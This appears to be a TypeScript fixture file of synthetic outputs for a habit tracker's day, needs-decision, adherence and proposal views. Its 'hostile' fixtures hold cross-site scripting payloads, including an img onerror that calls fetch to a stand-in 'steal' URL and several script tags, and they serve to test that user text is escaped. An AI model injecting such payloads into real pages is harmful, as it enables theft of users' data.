// Synthetic view tool results for the bench page and the tests. They follow each tool's
// output shape, including fields the views ignore. Never shipped in a view bundle.
import { ADHERENCE_DEFINITION } from "../../core/src/integration/domain";
import type { PreviewBehaviorOutput } from "../../../lib/mcp/apps/preview-behavior";
import type { ShowAdherenceOutput } from "../../../lib/mcp/apps/show-adherence";
import type { ShowDayOutput } from "../../../lib/mcp/apps/show-day";
import type { ShowNeedsDecisionOutput } from "../../../lib/mcp/apps/show-needs-decision";
import type { OccurrenceStatus } from "./contract";

/** The server's own `show_day` output type (Ticket 376), so a fixture cannot drift from it. */
export type FixtureDay = ShowDayOutput;
export type FixtureOccurrence = ShowDayOutput["occurrences"][number];
export type FixtureParentGroup = ShowDayOutput["parent_groups"][number];
export type FixtureNeedsDecision = ShowNeedsDecisionOutput;
export type FixtureAdherence = ShowAdherenceOutput;
export type FixtureBehaviorPreview = PreviewBehaviorOutput;

const TIMEZONE = "America/New_York";
const TODAY = "2026-11-25";
export const STATUS_LABEL = { unresolved: "Unresolved", completed: "Completed", not_completed: "Not Completed" } as const satisfies Record<OccurrenceStatus, string>;

const uuid = (n: number) => `00000000-0000-4000-8000-${String(n).padStart(12, "0")}`;

type Seed = {
  n: number;
  title: string;
  /** UTC instant of the planned start. */
  at: string;
  label: string;
  /** The day it belongs to. Defaults to today. */
  date?: string;
  status?: OccurrenceStatus;
  note?: string | null;
  origin?: "opportunity";
  addedBy?: FixtureOccurrence["added_by"];
  alongside?: boolean | null;
  connector?: { source: string; source_label: string };
  movedTo?: string;
  parent?: { n: number; title: string };
};

function occurrence(seed: Seed): FixtureOccurrence {
  const status = seed.status ?? "unresolved";
  const date = seed.date ?? TODAY;
  const base: FixtureOccurrence = {
    id: uuid(seed.n),
    behavior_id: uuid(1000 + seed.n),
    behavior_title: seed.title,
    category_name: null,
    local_date: date,
    timezone: TIMEZONE,
    scheduled_for: seed.at,
    effective_start_at: seed.movedTo ?? seed.at,
    move: seed.movedTo ? { planned_start_at: seed.at, start_at: seed.movedTo, end_at: seed.movedTo } : null,
    schedule: { kind: "exact", preset: null, start_time: "07:30", end_time: null, label: seed.movedTo ? zonedLabel(seed.movedTo) : seed.label },
    status,
    status_label: STATUS_LABEL[status],
    needs_decision: date < TODAY && status === "unresolved",
    origin: seed.origin ?? "scheduled",
    added_by: seed.origin ? seed.addedBy ?? "user" : null,
    completed_at: status === "completed" ? "2026-11-25T13:05:00Z" : null,
    status_marked_at: status === "unresolved" ? null : "2026-11-25T13:05:00Z",
    note: seed.note ?? null,
    parent_behavior_id: seed.parent ? uuid(seed.parent.n) : null,
    parent_title: seed.parent?.title ?? null,
    updated_at: "2026-11-25T13:05:00Z",
    revision: `r1-${seed.n}`,
    connector_completion: seed.connector ?? null,
  };
  // `alongside` is absent outside the alongside contract edition, so a seed without it adds no key.
  return "alongside" in seed ? { ...base, alongside: seed.alongside } : base;
}

/** The server's rollup of one parent slot. Only the mock server and the fixtures call it; the view never does. */
export function rollup(parent: { n: number; title: string }, slotKey: string, label: string, children: FixtureOccurrence[]): FixtureParentGroup {
  const count = (status: OccurrenceStatus) => children.filter((child) => child.status === status).length;
  const completed = count("completed");
  const notCompleted = count("not_completed");
  const unresolved = count("unresolved");
  const derived = completed === children.length ? "completed" : notCompleted === children.length ? "not_completed" : unresolved === children.length ? "unresolved" : "partial";
  return {
    parent_behavior_id: uuid(parent.n),
    title: parent.title,
    local_date: children[0]?.local_date ?? TODAY,
    slot_key: slotKey,
    scheduled_time_label: label,
    derived_status: derived,
    progress_label: `${completed}/${children.length}`,
    completed_count: completed,
    not_completed_count: notCompleted,
    unresolved_count: unresolved,
    total_count: children.length,
    needs_decision: children.some((child) => child.needs_decision),
    occurrence_ids: children.map((child) => child.id),
  };
}

/** The instant of a local time on the fixture's today. New York is five hours behind UTC in November. */
export function zonedInstant(time: string): string {
  return new Date(Date.parse(`${TODAY}T${time}:00Z`) + 5 * 3_600_000).toISOString();
}

/** An instant as a time in the fixtures' timezone, "4:30 PM". */
export function zonedLabel(instant: string): string {
  return new Intl.DateTimeFormat("en-US", { hour: "numeric", minute: "2-digit", timeZone: TIMEZONE }).format(new Date(instant));
}

/** The row an added opportunity makes. Only the mock server calls it. */
export function addedOccurrence(n: number, behavior: { behavior_id: string; title: string }, at: string, label: string, completed: boolean): FixtureOccurrence {
  return { ...occurrence({ n: 900 + n, title: behavior.title, at, label, origin: "opportunity", addedBy: "mcp", status: completed ? "completed" : "unresolved" }),
    behavior_id: behavior.behavior_id };
}

function day(parts: Partial<FixtureDay> & { occurrences: FixtureOccurrence[] }): FixtureDay {
  return {
    local_date: TODAY,
    is_today: true,
    timezone: TIMEZONE,
    today_local_date: TODAY,
    day_note: null,
    parent_groups: [],
    needs_decision: { count: 0, truncated: false },
    freshness: { as_of: "2026-11-25T14:00:00Z", occurrences_generated_through: "2026-12-25" },
    day_note_revision: parts.day_note ? "r1-day" : null,
    move_options: null,
    opportunities: { behaviors: [], truncated: false },
    ...parts,
  };
}

const WALK: Seed = { n: 1, title: "Morning walk", at: "2026-11-25T12:30:00Z", label: "7:30 AM" };
const VITAMINS: Seed = { n: 2, title: "Vitamins", at: "2026-11-25T13:00:00Z", label: "8:00 AM", status: "completed", note: "Took them with breakfast." };
const READ: Seed = { n: 3, title: "Read", at: "2026-11-26T02:30:00Z", label: "9:30 PM", status: "not_completed" };
const SKIN = { n: 500, title: "Skin routine" };

const HOSTILE_NOTE = "<img src=x onerror=\"fetch('https://example.com/steal')\"><script>fetch('https://example.com/x')</script> & \"quotes\" </textarea><style>*{display:none}</style>";
const LONG_WORD = "Supercalifragilisticexpialidocious".repeat(6);

export const FIXTURE_DAYS = {
  /** Three plain rows, a day note, four earlier items in Needs decision and one moved item. */
  normal: () => day({
    day_note: "Flight home lands at 6. Keep the evening light.",
    needs_decision: { count: 4, truncated: false },
    occurrences: [
      occurrence(WALK),
      occurrence(VITAMINS),
      occurrence({ n: 4, title: "Stretch", at: "2026-11-25T17:00:00Z", label: "12:00 PM", movedTo: "2026-11-25T20:30:00Z" }),
      occurrence(READ),
    ],
  }),
  /** Everything Ticket 437 added: a day note, a moved item, a routine, an added item and three opportunities. */
  controls: () => {
    const steps = [
      occurrence({ n: 20, title: "Cleanser", at: "2026-11-25T12:00:00Z", label: "7:00 AM", status: "completed", parent: SKIN }),
      occurrence({ n: 21, title: "Moisturizer", at: "2026-11-25T12:00:00Z", label: "7:00 AM", parent: SKIN }),
    ];
    return day({
      day_note: "Flight home lands at 6. Keep the evening light.",
      occurrences: [
        ...steps, occurrence(VITAMINS),
        occurrence({ n: 4, title: "Stretch", at: "2026-11-25T17:00:00Z", label: "12:00 PM", movedTo: "2026-11-25T20:30:00Z" }),
        occurrence({ n: 31, title: "Water the plants", at: "2026-11-25T21:00:00Z", label: "4:00 PM", origin: "opportunity", addedBy: "user" }),
        occurrence({ n: 5, title: "Strength", at: "2026-11-25T23:00:00Z", label: "6:00 PM" }),
      ],
      parent_groups: [rollup(SKIN, "2026-11-25T12:00:00Z", "7:00 AM", steps)],
      opportunities: { behaviors: [
        { behavior_id: uuid(800), title: "Call Mom" }, { behavior_id: uuid(801), title: "Mobility walk" }, { behavior_id: uuid(802), title: "Tidy the desk" },
      ], truncated: false },
    });
  },
  empty: () => day({ occurrences: [] }),
  /** One earlier item: the singular count line. */
  oneEarlier: () => day({ needs_decision: { count: 1, truncated: false }, occurrences: [occurrence(WALK)] }),
  /** More than 100 earlier items: the server reports 100 and `truncated`. */
  manyEarlier: () => day({ needs_decision: { count: 100, truncated: true }, occurrences: [occurrence(WALK)] }),
  /** Hevy marked the workout Completed; the person marked Vitamins. */
  connector: () => day({
    occurrences: [
      occurrence({ n: 10, title: "Gym", at: "2026-11-25T11:00:00Z", label: "6:00 AM", status: "completed", connector: { source: "hevy", source_label: "Hevy" } }),
      occurrence(VITAMINS),
    ],
  }),
  /** One parent slot with three steps, one Completed, beside a plain row. */
  parent: () => {
    const steps = [
      occurrence({ n: 20, title: "Cleanser", at: "2026-11-25T12:00:00Z", label: "7:00 AM", status: "completed", parent: SKIN }),
      occurrence({ n: 21, title: "Moisturizer", at: "2026-11-25T12:00:00Z", label: "7:00 AM", parent: SKIN }),
      occurrence({ n: 22, title: "Sunscreen", at: "2026-11-25T12:00:00Z", label: "7:00 AM", parent: SKIN }),
    ];
    return day({ occurrences: [...steps, occurrence(WALK)], parent_groups: [rollup(SKIN, "2026-11-25T12:00:00Z", "7:00 AM", steps)] });
  },
  /** Rows added from the person's opportunities, by each source. */
  opportunity: () => day({
    occurrences: [
      occurrence({ n: 30, title: "Call Mom", at: "2026-11-25T15:00:00Z", label: "10:00 AM", origin: "opportunity", addedBy: "user" }),
      occurrence({ n: 31, title: "Water the plants", at: "2026-11-25T16:00:00Z", label: "11:00 AM", origin: "opportunity", addedBy: "daily_brief" }),
      occurrence({ n: 32, title: "Tidy the desk", at: "2026-11-25T18:00:00Z", label: "1:00 PM", origin: "opportunity", addedBy: "mcp" }),
      occurrence(WALK),
    ],
  }),
  /** `alongside` true, false, null and absent. Only the first shows "Alongside". */
  alongside: () => day({
    occurrences: [
      occurrence({ n: 40, title: "Podcast", at: "2026-11-25T12:30:00Z", label: "7:30 AM", alongside: true }),
      occurrence({ n: 41, title: "Deep work", at: "2026-11-25T14:00:00Z", label: "9:00 AM", alongside: false }),
      occurrence({ n: 42, title: "Laundry", at: "2026-11-25T16:00:00Z", label: "11:00 AM", alongside: null }),
      occurrence({ n: 43, title: "Journal", at: "2026-11-26T02:00:00Z", label: "9:00 PM" }),
    ],
  }),
  /** Markup, script and very long text in every field the person writes. */
  hostile: () => day({
    day_note: `${HOSTILE_NOTE}\n${LONG_WORD}`,
    opportunities: { behaviors: [{ behavior_id: uuid(803), title: `<img src=x onerror=alert(1)> ${LONG_WORD}` }], truncated: true },
    occurrences: [
      occurrence({ n: 50, title: "<b>Bold</b> <script>alert(1)</script> title", at: "2026-11-25T12:30:00Z", label: "7:30 AM", note: HOSTILE_NOTE }),
      occurrence({ n: 51, title: `A very long Behavior title that keeps going so the row has to wrap on a phone ${LONG_WORD}`, at: "2026-11-25T13:00:00Z", label: "8:00 AM", note: `${LONG_WORD}\n\nSecond paragraph.\n- a line\n- another line` }),
    ],
  }),
} satisfies Record<string, () => FixtureDay>;

export type FixtureDayId = keyof typeof FIXTURE_DAYS;
export const HOSTILE_NOTE_TEXT = HOSTILE_NOTE;

type NeedsDecisionFixtureDay = FixtureNeedsDecision["days"][number];

const earlierDay = (local_date: string, occurrences: FixtureOccurrence[], parent_groups: FixtureParentGroup[] = []): NeedsDecisionFixtureDay =>
  ({ local_date, occurrences, parent_groups });

/** One plain item on each of `count` days, from yesterday back. */
const plainDays = (count: number, from = 0): NeedsDecisionFixtureDay[] => Array.from({ length: count }, (_, index) => {
  const n = from + index;
  const date = new Date(Date.UTC(2026, 10, 24 - n)).toISOString().slice(0, 10);
  return earlierDay(date, [occurrence({ n: 600 + n, title: `Read, ${n + 1} back`, at: `${date}T14:00:00Z`, label: "9:00 AM", date })]);
});

/** Every day in the lookback. The mock server pages them and computes the counts. */
function needsDecision(days: NeedsDecisionFixtureDay[]): FixtureNeedsDecision {
  return {
    timezone: TIMEZONE, today_local_date: TODAY, lookback_start_local_date: "2026-08-27",
    total_count: days.flatMap((entry) => entry.occurrences).filter((entry) => entry.status === "unresolved").length, truncated: false,
    before_local_date: null, has_more_days: false, next_before_local_date: null, days,
    freshness: { as_of: "2026-11-25T14:00:00Z", occurrences_generated_through: "2026-12-25" },
  };
}

export const FIXTURE_NEEDS_DECISION = {
  /** Yesterday with a parent slot, the day before with a note, and an item already decided today. */
  normal: () => {
    const [first, second] = ["2026-11-24", "2026-11-22"];
    const steps = [
      occurrence({ n: 20, title: "Cleanser", at: `${first}T12:00:00Z`, label: "7:00 AM", date: first, parent: SKIN }),
      occurrence({ n: 21, title: "Moisturizer", at: `${first}T12:00:00Z`, label: "7:00 AM", date: first, parent: SKIN }),
    ];
    return needsDecision([
      earlierDay(first, [...steps, occurrence({ ...WALK, at: `${first}T12:30:00Z`, date: first })], [rollup(SKIN, `${first}T12:00:00Z`, "7:00 AM", steps)]),
      earlierDay(second, [
        occurrence({ ...VITAMINS, at: `${second}T13:00:00Z`, date: second, status: "unresolved" }),
        occurrence({ ...READ, at: `${second}T23:30:00Z`, label: "6:30 PM", date: second, status: "unresolved" }),
      ]),
    ]);
  },
  empty: () => needsDecision([]),
  /** Twenty days with one item each: five load at first. */
  manyDays: () => needsDecision(plainDays(20)),
  /** More than 100 outstanding items. */
  over100: () => needsDecision([
    earlierDay("2026-11-24", Array.from({ length: 101 }, (_, index) =>
      occurrence({ n: 700 + index, title: `Item ${index + 1}`, at: "2026-11-24T14:00:00Z", label: "9:00 AM", date: "2026-11-24" }))),
  ]),
  /** Everything was decided today: the rows stay so each can be changed. */
  allDecided: () => needsDecision([
    earlierDay("2026-11-24", [occurrence({ ...WALK, at: "2026-11-24T12:30:00Z", date: "2026-11-24", status: "completed" })]),
  ]),
  hostile: () => needsDecision([
    earlierDay("2026-11-24", [
      occurrence({ n: 50, title: "<b>Bold</b> <script>alert(1)</script> title", at: "2026-11-24T12:30:00Z", label: "7:30 AM", date: "2026-11-24", note: HOSTILE_NOTE }),
      occurrence({ n: 51, title: `A long title ${LONG_WORD}`, at: "2026-11-24T13:00:00Z", label: "8:00 AM", date: "2026-11-24", note: LONG_WORD }),
    ]),
  ]),
} satisfies Record<string, () => FixtureNeedsDecision>;

export type FixtureNeedsDecisionId = keyof typeof FIXTURE_NEEDS_DECISION;

type CreateArguments = Extract<FixtureBehaviorPreview["write"], { tool: "create_behavior" }>["arguments"];
type UpdateArguments = Omit<Extract<FixtureBehaviorPreview["write"], { tool: "update_behavior" }>["arguments"], "expected_revision">;
/** What the AI client proposed, and what the mock server holds for an update. */
export type FixtureProposal =
  | Readonly<{ create: CreateArguments }>
  | Readonly<{ update: UpdateArguments; stored: CreateArguments }>;

const dailyAt = (start_time: string) => [{ recurrence: { frequency: "daily" as const, interval: 1 }, time_entries: [{ kind: "exact" as const, start_time }] }];
const GYM: CreateArguments = {
  title: "Gym", default_duration_minutes: 60,
  schedules: [{ recurrence: { frequency: "weekly", interval: 1, days_of_week: ["monday", "wednesday", "friday"] }, time_entries: [{ kind: "exact", start_time: "18:00" }] }],
};

export const FIXTURE_PROPOSALS = {
  /** A routine with three steps that follow it. */
  normal: () => ({ create: {
    title: "Morning skincare", default_duration_minutes: 15, schedules: dailyAt("07:30"),
    sub_behaviors: [{ title: "Cleanser" }, { title: "Vitamin C serum" }, { title: "Sunscreen" }],
  } }),
  weekly: () => ({ create: GYM }),
  /** Two times a day: nothing in the schedule can be edited in place. */
  twoTimes: () => ({ create: {
    title: "Vitamins", description: "With food.", end_on: "2026-12-31",
    schedules: [{ recurrence: { frequency: "daily", interval: 1 }, time_entries: [{ kind: "exact", start_time: "08:00" }, { kind: "range", preset: "evening" }] }],
  } }),
  update: () => ({ update: { behavior_id: uuid(801), default_duration_minutes: 45 }, stored: GYM }),
  unchanged: () => ({ update: { behavior_id: uuid(801), title: "Gym" }, stored: GYM }),
  hostile: () => ({ create: {
    title: `<b>Bold</b> <script>alert(1)</script> ${LONG_WORD.slice(0, 100)}`, description: HOSTILE_NOTE, schedules: dailyAt("07:30"), sub_behaviors: [{ title: "<img src=x>" }],
  } }),
} satisfies Record<string, () => FixtureProposal>;

export type FixtureProposalId = keyof typeof FIXTURE_PROPOSALS;

type CountSeed = readonly [completed: number, notCompleted: number, unresolved?: number, opportunities?: number];
const counts = ([completed, not_completed, unresolved = 0, opportunity_completed_count = 0]: CountSeed) => ({
  completed, not_completed, unresolved, needs_decision: unresolved, opportunity_completed_count,
  adherence_rate: completed + not_completed === 0 ? null : completed / (completed + not_completed),
});
const TRAVEL = { id: uuid(951), label: "Travel", start_local_date: "2026-11-21", end_local_date: "2026-11-23", ongoing: false };

type AdherenceSeed = { start: string; end?: string; days: number | null; overall: CountSeed; behaviors: readonly (readonly [string, ...CountSeed])[]; split?: { inside: CountSeed; outside: CountSeed; periods?: FixturePeriod[]; more?: boolean } };
type FixturePeriod = NonNullable<FixtureAdherence["period_split"]>["periods"][number];

function adherence(seed: AdherenceSeed): FixtureAdherence {
  return {
    timezone: TIMEZONE, today_local_date: TODAY, start_local_date: seed.start, end_local_date: seed.end ?? TODAY, days: seed.days,
    adherence_definition: ADHERENCE_DEFINITION, overall: counts(seed.overall),
    behaviors: seed.behaviors.map(([behavior_title, ...rest], index) => ({ behavior_id: uuid(900 + index), behavior_title, ...counts(rest) })),
    period_split: seed.split ? { periods: seed.split.periods ?? [TRAVEL], more_periods: seed.split.more ?? false, inside: counts(seed.split.inside), outside: counts(seed.split.outside) } : null,
  };
}

const week = () => adherence({ start: "2026-11-19", days: 7, overall: [19, 5, 2, 3], split: { inside: [7, 3], outside: [12, 2, 2] },
  behaviors: [["Vitamins", 7, 0], ["Morning walk", 5, 2], ["Read", 4, 2, 1], ["Gym", 3, 1, 1]] });
const month = () => adherence({ start: "2026-10-27", days: 30, overall: [74, 16, 4, 11], split: { inside: [7, 3], outside: [67, 13, 4] },
  behaviors: [["Vitamins", 28, 2], ["Morning walk", 22, 7, 1], ["Read", 15, 5, 2], ["Gym", 9, 2, 1]] });

/** What opens the view, and what the 7-day and 30-day buttons read. */
export type FixtureAdherenceSet = Readonly<{ open: FixtureAdherence; week: FixtureAdherence; month: FixtureAdherence }>;

export const FIXTURE_ADHERENCE = {
  normal: () => ({ open: week(), week: week(), month: month() }),
  /** Dates the person named, in another year. */
  custom: () => ({ open: adherence({ start: "2025-12-01", end: "2026-01-31", days: null, overall: [40, 10], behaviors: [["Read", 40, 10]] }), week: week(), month: month() }),
  empty: () => ({ open: adherence({ start: "2026-11-19", days: 7, overall: [0, 0], behaviors: [] }), week: week(), month: month() }),
  /** Items exist, but none is Completed or Not Completed. */
  unresolvedOnly: () => ({ open: adherence({ start: "2026-11-19", days: 7, overall: [0, 0, 6], behaviors: [["Read", 0, 0, 6]] }), week: week(), month: month() }),
  /** Twelve Behaviors: eight show at first. Two Periods overlap. */
  many: () => ({ open: adherence({ start: "2026-11-19", days: 7, overall: [60, 24, 3],
    split: { inside: [10, 5], outside: [50, 19, 3], periods: [{ ...TRAVEL, id: uuid(950), label: "Sick", start_local_date: "2026-11-19", end_local_date: "2026-11-20" }, TRAVEL] },
    behaviors: Array.from({ length: 12 }, (_, index) => [`Behavior ${index + 1}`, 5, 2] as const) }), week: week(), month: month() }),
  hostile: () => ({ open: adherence({ start: "2026-11-19", days: 7, overall: [5, 2], split: { inside: [2, 1], outside: [3, 1], periods: [{ ...TRAVEL, label: "<img src=x onerror=alert(1)>" }] },
    behaviors: [["<b>Bold</b> <script>alert(1)</script> title", 3, 1], [`A long title ${LONG_WORD}`, 2, 1]] }), week: week(), month: month() }),
} satisfies Record<string, () => FixtureAdherenceSet>;

export type FixtureAdherenceId = keyof typeof FIXTURE_ADHERENCE;
